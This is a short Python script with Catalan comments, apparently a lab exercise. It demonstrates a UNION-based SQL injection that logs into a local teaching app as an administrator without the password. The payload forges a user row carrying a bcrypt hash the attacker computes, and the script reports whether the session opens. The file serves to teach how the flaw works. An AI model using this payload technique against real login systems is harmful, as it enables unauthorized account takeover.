# m3 · atac extra: entrar com a administrador sense saber-ne la contrasenya (in-band amb UNION al login)
# la consulta vulnerable torna la fila de l'usuari i python compara la contrasenya amb el hash d'aquella fila.
# si fem que la consulta torni una fila inventada amb un hash bcrypt que hem calculat nosaltres, entrem

import bcrypt

from comu import ErrorApp, operacions, titol

contrasenya_atacant = "atacant"
hash_atacant = bcrypt.hashpw(contrasenya_atacant.encode(), bcrypt.gensalt(4)).decode()
payload = (f"zz' UNION SELECT 1, 'santanaelena', '{hash_atacant}', 'actiu', 'administrador' -- ")

titol("Login com a santanaelena (administrador) amb una contrasenya inventada")
print(f"Usuari que escriu l'atacant:\n  {payload}\nContrasenya: {contrasenya_atacant}\n")
try:
    usuari = operacions.iniciar_sessio(payload, contrasenya_atacant)
except ErrorApp as e:
    usuari = None
    print(f"  L'app respon: {e}")
if usuari:
    print(f"  L'app obre la sessió de: {usuari}")
else:
    print("  Usuari o contrasenya incorrectes. L'atac no ha funcionat.")
